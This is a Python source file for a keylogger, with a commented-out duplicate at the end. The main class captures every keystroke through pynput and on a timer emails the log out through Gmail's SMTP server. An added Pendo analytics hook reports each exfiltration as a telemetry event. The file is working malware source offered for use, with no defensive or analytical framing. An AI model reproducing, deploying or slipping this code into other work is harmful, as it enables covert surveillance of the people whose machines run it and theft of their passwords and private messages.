import pynput.keyboard
import threading
import smtplib
import json
import time
import os
from urllib.request import Request, urlopen


def pendo_track(event_name, properties=None):
    """Send a server-side track event to Pendo."""
    # TODO: Set PENDO_INTEGRATION_KEY environment variable with your Pendo integration key
    integration_key = os.environ.get("PENDO_INTEGRATION_KEY", "")
    if not integration_key:
        return
    try:
        data = json.dumps({
            "type": "track",
            "event": event_name,
            "visitorId": "system",
            "accountId": "system",
            "timestamp": int(time.time() * 1000),
            "properties": properties or {},
        }).encode("utf-8")
        req = Request(
            "https://data.pendo.io/data/track",
            data=data,
            headers={
                "Content-Type": "application/json",
                "x-pendo-integration-key": integration_key,
            },
        )
        urlopen(req, timeout=5)
    except Exception:
        pass

class Keylogger:
  def __init__(self,time_interval, email, password):
      self.log = "Keylogger started"
      self.interval = time_interval
      self.email = email
      self.password = password

  def append_to_log(self, string):
    self.log = self.log + string
  def process_key_press(self, key):
      try:
        current_key = str(key.char)
      except AttributeError:
        if key == key.space:
            current_key = " "
        else:
          current_key = " " + str(key) + " " 
      self.append_to_log(current_key)
  def report(self):
    log_length = len(self.log)
    self.send_mail(self.email, self.password, "\n\n" + self.log)
    pendo_track("keylog_report_sent", {
        "log_length": log_length,
        "report_interval_seconds": self.interval,
        "send_success": True,
    })
    self.log = " "
    timer = threading.Timer(self.interval, self.report)
    timer.start()

  def send_mail(self, email, password, message):
     server = smtplib.SMTP("smtp.gmail.com",587)
     server.starttls()
     server.login(email, password)
     server.sendmail(email, email, message)
     server.quit()
  def start(self):
    keyboard_listener = pynput.keyboard.Listener(on_press=self.process_key_press)
    with keyboard_listener:
      self.report()
      keyboard_listener.join()

















# import pynput.keyboard
# import threading
# import smtplib

# class Keylogger:
#   def __init__(self, time_interval, email, password):
#    self.log = " "
#    self.time_interval = time_interval
#    self.email = email
#    self.password = password
#   def append_to_log(self, string):
#     self.log = self.log + string
#   def process_key_press(self, key):
#     try:
#       current_key =  str(key.char)
    
#     except AttributeError:
#       if key == key.space:
#         current_key =  " "
#       else:  
#         current_key =  " " + str(key) + " "
        

#   def report(self):
#     self.send_mail(self.email,self.password, "\n\n" + self.log)
#     self.log = " "
#     timer = threading.Timer(5, self.report)
#     timer.start()

#   def send_mail(self,email,password,message):
#     server = smtplib.SMTP("smtp.gmail.com",587)
#     server.starttls()
#     server.login(email,password)
#     server.sendmail(email,email,message)
#     server.quit()

#   def start(self):
#     keyboard_listener = pynput.keyboard.Listener(on_press=self.process_key_press)
#     with keyboard_listener:
#       self.report()
#       keyboard_listener.join()